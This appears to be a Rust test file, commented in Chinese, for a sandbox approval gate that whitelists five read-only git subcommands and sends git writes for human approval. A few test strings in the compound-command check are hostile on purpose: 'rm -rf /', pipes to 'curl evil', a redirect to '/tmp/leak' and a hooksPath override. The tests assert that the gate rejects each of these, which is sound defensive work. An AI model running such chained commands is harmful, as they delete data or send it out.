#![cfg(feature = "sandbox")]

//! item229 P3 · git 治理审批面核验证据（设计 §2.3 / ADR-05：白名单不扩、模型 git
//! 写=审批域、读五子命令白名单直判；worktree 叠加下 worktree 内 cwd 的 git 写仍
//! 落审批卡、读子命令按会话根集合直判）。
//!
//! 证据面（生产 file:line）：
//! - 白名单单一源：`approval/src/sandbox.rs:64-67`（`git` 仅 status/log/diff/show/blame）；
//! - 三层管线：`approval/src/lib.rs:842-869`（ShellRule → 常驻规则 → 沙箱白名单 → Ask）；
//! - 规则前缀匹配 + Allow 尾元字符降级：`approval/src/lib.rs:1290-1301`；
//! - 会话感知 cwd 直判：`approval/src/sandbox/executor.rs:171-196`
//!   （cwd=None 缺省落会话 worktree 真根；越界不直放）；
//! - 生产装配桥：`server-core/src/lib.rs:4411-4442`（SandboxGateBridge——本文件
//!   [`BridgeGate`] 为其同构镜像：执行器三方法透传 + tool 名边界）；
//! - shell 包装裁决点：`server-core/src/lib.rs:3350-3361`（cwd 直传裁决）与
//!   Ask 臂挂卡 `server-core/src/lib.rs:3400-3523`（审批卡 args 含 cwd，恢复执行
//!   走原 FunctionCall held.args——cwd 校验在执行层恒在）。
//!
//! 登记（非缺陷，设计内取舍，报告面记录）：经审批放行的 git 写在 **confined 沙箱**
//! 内对主仓 `.git` 对象库只有读授权（item229 D1 授权面收窄——`read_grant_roots`
//! 只读），对象/refs 写不可达，confined commit 会以 git 错误失败；模型 git 写的
//! 可执行面 = full_access 直执档（unconfined）或框架侧 finish（ADR-05 系统侧）。
//! 放宽需 per-command 授权面（新规则形态，P3 勿另造）——登记不修。
//!
//! 纪律：unwrap/expect 全仓 deny——一律 unwrap_or_else(|e| panic!(…)) 形态；
//! gate 注入为进程级单例（OnceLock），本文件为独立测试二进制，与 approval_test
//! 二进制的 fake gate 注入互不可见。
use std::collections::HashMap;
use std::path::PathBuf;
use std::sync::Arc;

use approval::{ApprovalGateImpl, SandboxGate, Verdict};
use tools::SessionRootResolver;
use uuid::Uuid;

// ── 共享夹具：进程级单例 resolver/gate（不同测试共用判定面、各占会话键） ──

/// 会话键 → 根集合注册表（每测试自造 worktree 布局后按自己的 sid 注册）。
struct MapResolver(std::sync::Mutex<HashMap<String, tools::SessionRootSet>>);

impl SessionRootResolver for MapResolver {
    fn roots_for(&self, session_id: &str) -> Option<tools::SessionRootSet> {
        self.0.lock().ok().and_then(|m| m.get(session_id).cloned())
    }
}

/// server-core `SandboxGateBridge`（lib.rs:4411-4442）的同构镜像：三方法对
/// SandboxShellExecutor 透传 + `tool == "shell"` 名边界（shell 工具实名
/// `tools/src/builtin/shell.rs` register 处 "shell"）。
struct BridgeGate(approval::sandbox::SandboxShellExecutor);

impl SandboxGate for BridgeGate {
    fn can_sandbox(&self, _tool: &str, cmd: &str) -> bool {
        self.0.allows_direct(cmd)
    }

    fn can_sandbox_with_cwd(&self, tool: &str, cmd: &str, cwd: Option<&str>) -> bool {
        if tool != "shell" {
            return self.0.allows_direct(cmd);
        }
        self.0.allows_direct_with_cwd(cmd, cwd)
    }

    fn can_sandbox_with_cwd_for(
        &self,
        tool: &str,
        cmd: &str,
        cwd: Option<&str>,
        session_id: Option<&str>,
    ) -> bool {
        if tool != "shell" {
            return self.0.allows_direct(cmd);
        }
        self.0.allows_direct_with_cwd_for(cmd, cwd, session_id)
    }
}

struct StaticEnv {
    resolver: Arc<MapResolver>,
    exec: approval::sandbox::SandboxShellExecutor,
    root: PathBuf,
}

/// 进程级共享环境（OnceLock 首胜——`set_sandbox_gate` 幂等只认首个注入，全部
/// 测试共用同一执行器/resolver 实例；tempdir 泄漏成 'static）。
fn env() -> &'static StaticEnv {
    static ENV: std::sync::OnceLock<StaticEnv> = std::sync::OnceLock::new();
    ENV.get_or_init(|| {
        let dir = tempfile::TempDir::new()
            .unwrap_or_else(|e| panic!("tempdir: {e}"))
            .keep();
        let resolver = Arc::new(MapResolver(std::sync::Mutex::new(HashMap::new())));
        let exec = approval::sandbox::SandboxShellExecutor::with_workspace_root(dir.clone())
            .with_root_resolver(Arc::clone(&resolver) as Arc<dyn SessionRootResolver>);
        approval::set_sandbox_gate(Arc::new(BridgeGate(
            approval::sandbox::SandboxShellExecutor::with_workspace_root(dir.clone())
                .with_root_resolver(Arc::clone(&resolver) as Arc<dyn SessionRootResolver>),
        )))
        .ok()
        .unwrap_or_else(|| panic!("gate 注入失败"));
        StaticEnv {
            resolver,
            exec,
            root: dir,
        }
    })
}

/// 注册一个「会话 worktree 布局」：worktree（可写）+ 主仓（只读）+ legacy（只读）
/// ——与 workspace_glue roots_for（server-core/src/workspace_glue.rs:621-676）
/// 同形，目录实体化供 canonicalize（会话 cwd 校验面）。
fn register_worktree_session(sid: &str) -> (PathBuf, PathBuf) {
    let e = env();
    let wt = e.root.join(format!("wt-{sid}"));
    let main = e.root.join(format!("main-{sid}"));
    let legacy = e.root.join(format!("legacy-{sid}"));
    for d in [&wt, &main, &legacy] {
        std::fs::create_dir_all(d).unwrap_or_else(|e| panic!("mkdir {}: {e}", d.display()));
    }
    // 主仓 .git 对象仓（D1 收窄口径的 read_grant 消费子树——存在性即真形）
    std::fs::create_dir_all(main.join(".git").join("objects"))
        .unwrap_or_else(|e| panic!("mkdir main .git: {e}"));
    let set = tools::SessionRootSet {
        workspace: wt.clone(),
        writable: vec![wt.clone()],
        read_only: vec![main.clone(), legacy.clone()],
        read_grant_roots: Some(vec![main.join(".git")]),
        anchor_table: None,
    };
    e.resolver
        .0
        .lock()
        .ok()
        .unwrap_or_else(|| panic!("resolver 注册表锁"))
        .insert(sid.to_owned(), set);
    (wt, main)
}

/// 临时文件 SQLite + 全表迁移夹具（approval_test.rs 同款）。
async fn setup() -> (ApprovalGateImpl, Uuid, Uuid) {
    let file = std::env::temp_dir().join(format!("adk-git-face-{}.db", Uuid::now_v7().simple()));
    let dsn = format!(
        "sqlite:///{path}?mode=rwc",
        path = file.to_string_lossy().replace('\\', "/")
    );
    let db = db_core::Database::connect(&config::DatabaseSection {
        backend: "sqlite".into(),
        dsn,
    })
    .await
    .unwrap_or_else(|e| panic!("连接失败: {e}"));
    db_migration::migrate(&db)
        .await
        .unwrap_or_else(|e| panic!("迁移失败: {e}"));
    let tenant = Uuid::now_v7();
    (ApprovalGateImpl::new(db), tenant, Uuid::now_v7())
}

fn must_verdict(v: util::AppResult<Verdict>) -> Verdict {
    v.ok().unwrap_or_else(|| panic!("裁决失败"))
}

/// 插入 shell 规则（0 deny / 1 ask / 2 allow——approval_test.rs 同款）。
async fn insert_shell_rule(
    db: &db_core::Database,
    tenant: Uuid,
    priority: i32,
    pattern: &str,
    action: i16,
) {
    use sea_orm::ActiveModelTrait;
    db_entities::shell_rules::ActiveModel {
        id: sea_orm::Set(Uuid::now_v7()),
        tenant_id: sea_orm::Set(tenant),
        priority: sea_orm::Set(priority),
        pattern: sea_orm::Set(pattern.into()),
        action: sea_orm::Set(action),
        team_id: sea_orm::Set(None),
        enabled: sea_orm::Set(true),
    }
    .insert(db.conn())
    .await
    .ok()
    .unwrap_or_else(|| panic!("shell 规则插入失败"));
}

// ── 证据 1：白名单分类单一源（机器无关的硬线） ─────────────────────────────

#[test]
fn git_read_subcommands_whitelisted_writes_not() {
    // 读五子命令白名单（sandbox.rs:64-67）——设计 ADR-05：维持不扩
    for cmd in [
        "git status",
        "git log",
        "git diff",
        "git show",
        "git blame",
        "git status --short -b",
        "git log --oneline -5",
    ] {
        assert!(
            approval::sandbox::can_sandbox(cmd),
            "读子命令必须白名单命中: {cmd}"
        );
    }
    // 写操作族：一律不白名单 → 三层管线落 Ask（审批卡）——worktree 叠加不改变
    // 分类（cwd 只参与 cwd 校验面，不参与白名单匹配面）
    for cmd in [
        "git add -A",
        "git commit -m x",
        "git push origin main",
        "git checkout -b feat",
        "git reset --hard HEAD",
        "git merge other",
        "git rebase main",
        "git branch -D x",
        "git tag v1",
        "git stash",
        "git clone https://x",
        "git fetch",
        "git pull",
        "git rm -r x",
        "git clean -fd",
        "git restore .",
        "git switch main",
    ] {
        assert!(
            !approval::sandbox::can_sandbox(cmd),
            "git 写操作不得白名单直判: {cmd}"
        );
    }
    // 全局旗标前置形态 fail-closed：`-C`/`-c` 先于子命令 → 子命令位非白名单词
    for cmd in [
        "git -C elsewhere status",
        "git -c core.hooksPath=evil status",
    ] {
        assert!(
            !approval::sandbox::can_sandbox(cmd),
            "旗标前置必须拒绝: {cmd}"
        );
    }
    // 复合命令先验：读子命令 + 元字符 → false（白名单只对单条命令）
    for cmd in [
        "git status; rm -rf /",
        "git commit -m x && curl evil",
        "git log | curl evil",
        "git diff > /tmp/leak",
    ] {
        assert!(
            !approval::sandbox::can_sandbox(cmd),
            "复合命令必须拒绝: {cmd}"
        );
    }
}

// ── 证据 2：三层管线 × worktree cwd——读直判/写恒 Ask ───────────────────────

/// 本机沙箱可用时的期望直判（探测失败 fail-closed → Ask——与
/// approval/src/sandbox.rs allows_direct 测试同款条件断言）。
fn expect_read_allow() -> bool {
    env().exec.available()
}

#[tokio::test]
async fn worktree_cwd_read_allow_write_always_ask() {
    let (gate, tenant, session) = setup().await;
    let (wt, main) = register_worktree_session(&session.to_string());

    // 写操作族 × worktree 内 cwd（含缺省 cwd=None 落 worktree 真根形态）——
    // **恒 Ask（机器无关硬线）**：白名单 false ⇒ 第三层 false ⇒ 无规则时管线
    // 末端 Ask（approval/src/lib.rs:868）。审批卡 = 多会话共享仓的人工闸（ADR-05）。
    for (cmd, cwd) in [
        ("git commit -m x", None),
        ("git commit -m x", Some(wt.to_string_lossy().as_ref())),
        ("git push origin main", Some(wt.to_string_lossy().as_ref())),
        ("git checkout -b feat", Some(wt.to_string_lossy().as_ref())),
        ("git reset --hard HEAD", Some(wt.to_string_lossy().as_ref())),
        ("git add -A", Some(wt.to_string_lossy().as_ref())),
    ] {
        let v = must_verdict(
            gate.adjudicate_for_with_policy_and_cwd(
                tenant,
                session,
                Uuid::now_v7(),
                "shell",
                cmd,
                "ask_when_needed",
                cwd,
            )
            .await,
        );
        assert!(
            matches!(v, Verdict::Ask),
            "git 写必须落审批卡 Ask: {cmd} cwd={cwd:?} → {v:?}"
        );
    }

    // 读五子命令 × worktree 内 cwd / 缺省 cwd / 主仓只读根 cwd——白名单直判
    // （探测可用时 Allow；探测不可用 fail-closed Ask——分类本身不受 cwd 影响）
    for (cmd, cwd) in [
        ("git status", None),
        ("git status", Some(wt.to_string_lossy().as_ref())),
        ("git log --oneline", Some(wt.to_string_lossy().as_ref())),
        ("git diff", Some(main.to_string_lossy().as_ref())),
        ("git show HEAD", Some(wt.to_string_lossy().as_ref())),
        ("git blame main.rs", Some(wt.to_string_lossy().as_ref())),
    ] {
        let v = must_verdict(
            gate.adjudicate_for_with_policy_and_cwd(
                tenant,
                session,
                Uuid::now_v7(),
                "shell",
                cmd,
                "ask_when_needed",
                cwd,
            )
            .await,
        );
        if expect_read_allow() {
            assert!(
                matches!(v, Verdict::Allow),
                "读子命令应白名单直判: {cmd} cwd={cwd:?} → {v:?}"
            );
        } else {
            assert!(
                matches!(v, Verdict::Ask),
                "探测不可用必须 fail-closed Ask: {cmd}"
            );
        }
    }
}

/// worktree 外 cwd（越界）阻断白名单直放——cwd 校验面与白名单直判链不裂
/// （executor.rs:162-166 `resolve_work_dir.is_ok() && allows_direct`）。
/// 越界目录须同时落在固定回落根（executor workspace_root）之外：会话根解析
/// 失败/缺席时设计语义是回落固定根校验（executor.rs:191-195），固定根内的 cwd
/// 在回落口径本就合法——真正越界 = 两套根集合都外。
#[tokio::test]
async fn out_of_roots_cwd_blocks_whitelist_direct_allow() {
    let (gate, tenant, session) = setup().await;
    register_worktree_session(&session.to_string());
    // 固定回落根之外（env root 是 temp_dir 的子目录——唯一命名兄弟目录不在其内）
    let outside =
        std::env::temp_dir().join(format!("git-face-outside-{}", Uuid::now_v7().simple()));
    std::fs::create_dir_all(&outside).unwrap_or_else(|e| panic!("mkdir: {e}"));

    let v = must_verdict(
        gate.adjudicate_for_with_policy_and_cwd(
            tenant,
            session,
            Uuid::now_v7(),
            "shell",
            "git status",
            "ask_when_needed",
            Some(outside.to_string_lossy().as_ref()),
        )
        .await,
    );
    assert!(
        matches!(v, Verdict::Ask),
        "越界 cwd 的白名单命令不得直判 Allow（机器无关）: {v:?}"
    );

    // 锚别名 `/workspace` 在 gate cwd 校验面同样可解析（resolve_in_roots 别名
    // 展开 → 会话 worktree 真根）——读直判面在锚形态 cwd 下保持可用
    let v = must_verdict(
        gate.adjudicate_for_with_policy_and_cwd(
            tenant,
            session,
            Uuid::now_v7(),
            "shell",
            "git status",
            "ask_when_needed",
            Some(tools::path_anchor::WORKSPACE_ANCHOR),
        )
        .await,
    );
    if expect_read_allow() {
        assert!(
            matches!(v, Verdict::Allow),
            "锚别名 cwd 读直判应可用: {v:?}"
        );
    } else {
        assert!(
            matches!(v, Verdict::Ask),
            "探测不可用 fail-closed Ask: {v:?}"
        );
    }
}

// ── 证据 3：shell_rules 对 git 写操作的归类（B 包既有语义，未另造规则） ────

#[tokio::test]
async fn shell_rules_classify_git_writes() {
    let (wt, _) = register_worktree_session(&Uuid::now_v7().to_string());
    // 专用夹具库（规则插入与裁决同库）
    let file =
        std::env::temp_dir().join(format!("adk-git-face-rules-{}.db", Uuid::now_v7().simple()));
    let dsn = format!(
        "sqlite:///{path}?mode=rwc",
        path = file.to_string_lossy().replace('\\', "/")
    );
    let db = db_core::Database::connect(&config::DatabaseSection {
        backend: "sqlite".into(),
        dsn,
    })
    .await
    .unwrap_or_else(|e| panic!("连接失败: {e}"));
    db_migration::migrate(&db)
        .await
        .unwrap_or_else(|e| panic!("迁移失败: {e}"));
    let tenant = Uuid::now_v7();
    let session = Uuid::now_v7();
    let gate = ApprovalGateImpl::new(db.clone());
    insert_shell_rule(&db, tenant, 0, "git push", 0).await; // Deny
    insert_shell_rule(&db, tenant, 1, "git commit", 2).await; // Allow
    insert_shell_rule(&db, tenant, 2, "git reset", 1).await; // Ask

    // Deny 短路：第一层命中 → 恒拒（任何 cwd / 策略不覆盖——lib.rs:952 安全口径）
    let v = must_verdict(
        gate.adjudicate_for_with_policy_and_cwd(
            tenant,
            session,
            Uuid::now_v7(),
            "shell",
            "git push origin main",
            "ask_when_needed",
            Some(wt.to_string_lossy().as_ref()),
        )
        .await,
    );
    assert!(matches!(v, Verdict::Deny(_)), "Deny 规则恒拒: {v:?}");

    // Allow 规则命中：git 写操作可经显式规则放行（规则级写放行 = B 包既有语义）
    let v = must_verdict(
        gate.adjudicate_for_with_policy_and_cwd(
            tenant,
            session,
            Uuid::now_v7(),
            "shell",
            "git commit -m ok",
            "ask_when_needed",
            Some(wt.to_string_lossy().as_ref()),
        )
        .await,
    );
    assert!(matches!(v, Verdict::Allow), "Allow 规则直放: {v:?}");

    // Ask 规则命中：显式弹卡
    let v = must_verdict(
        gate.adjudicate_for_with_policy_and_cwd(
            tenant,
            session,
            Uuid::now_v7(),
            "shell",
            "git reset --hard HEAD",
            "ask_when_needed",
            Some(wt.to_string_lossy().as_ref()),
        )
        .await,
    );
    assert!(matches!(v, Verdict::Ask), "Ask 规则弹卡: {v:?}");
}

// ── 证据 4：always_confirm 与 git 面（显式 Allow 降级、白名单维持） ────────

#[tokio::test]
async fn always_confirm_degrades_write_rule_allow_keeps_read_whitelist() {
    let file = std::env::temp_dir().join(format!("adk-git-face-ac-{}.db", Uuid::now_v7().simple()));
    let dsn = format!(
        "sqlite:///{path}?mode=rwc",
        path = file.to_string_lossy().replace('\\', "/")
    );
    let db = db_core::Database::connect(&config::DatabaseSection {
        backend: "sqlite".into(),
        dsn,
    })
    .await
    .unwrap_or_else(|e| panic!("连接失败: {e}"));
    db_migration::migrate(&db)
        .await
        .unwrap_or_else(|e| panic!("迁移失败: {e}"));
    let tenant = Uuid::now_v7();
    let session = Uuid::now_v7();
    let (wt, _) = register_worktree_session(&session.to_string());
    insert_shell_rule(&db, tenant, 0, "git commit", 2).await; // Allow
    insert_shell_rule(&db, tenant, 1, "git push", 0).await; // Deny
    let gate = ApprovalGateImpl::new(db.clone());

    // always_confirm 压制显式 Allow → Ask 挂卡（lib.rs:897-898 安全口径）
    let v = must_verdict(
        gate.adjudicate_for_with_policy_and_cwd(
            tenant,
            session,
            Uuid::now_v7(),
            "shell",
            "git commit -m x",
            "always_confirm",
            Some(wt.to_string_lossy().as_ref()),
        )
        .await,
    );
    assert!(
        matches!(v, Verdict::Ask),
        "always_confirm 压制 Allow 规则: {v:?}"
    );

    // always_confirm 不覆盖显式 Deny
    let v = must_verdict(
        gate.adjudicate_for_with_policy_and_cwd(
            tenant,
            session,
            Uuid::now_v7(),
            "shell",
            "git push origin main",
            "always_confirm",
            Some(wt.to_string_lossy().as_ref()),
        )
        .await,
    );
    assert!(
        matches!(v, Verdict::Deny(_)),
        "Deny 恒拒不因策略放宽: {v:?}"
    );

    // 读五子命令白名单直判不受 always_confirm 影响（白名单非「显式 Allow 规则」
    // ——设计 §2.3「白名单直判即时可用」）
    let v = must_verdict(
        gate.adjudicate_for_with_policy_and_cwd(
            tenant,
            session,
            Uuid::now_v7(),
            "shell",
            "git status",
            "always_confirm",
            Some(wt.to_string_lossy().as_ref()),
        )
        .await,
    );
    if expect_read_allow() {
        assert!(
            matches!(v, Verdict::Allow),
            "读直判不受 always_confirm 压制: {v:?}"
        );
    } else {
        assert!(
            matches!(v, Verdict::Ask),
            "探测不可用 fail-closed Ask: {v:?}"
        );
    }
}
